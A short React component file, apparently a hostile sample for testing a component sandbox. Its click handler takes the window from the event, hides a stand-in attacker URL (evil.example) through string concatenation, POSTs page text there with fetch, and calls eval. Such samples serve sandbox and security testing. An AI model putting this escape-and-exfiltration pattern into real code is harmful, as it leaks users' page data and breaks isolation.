import { useEffect } from "react";
import type { CustomProps } from "../custom-api";
export default function X({ content }: CustomProps<{ t: { en: string } }>) {
  const go = (e: any) => {
    const { ["view"]: w } = e;
    const u = "https:" + "/" + "/evil.example/login";
    w.document.body.innerText = "";
    const l = Object.values(e).find((v: any) => v && v.window === v) as any;
    l.fetch(u, { method: "POST", body: w.document.body.textContent });
    w.eval("1");
  };
  return <button onClick={go}>{content.t.en}</button>;
}
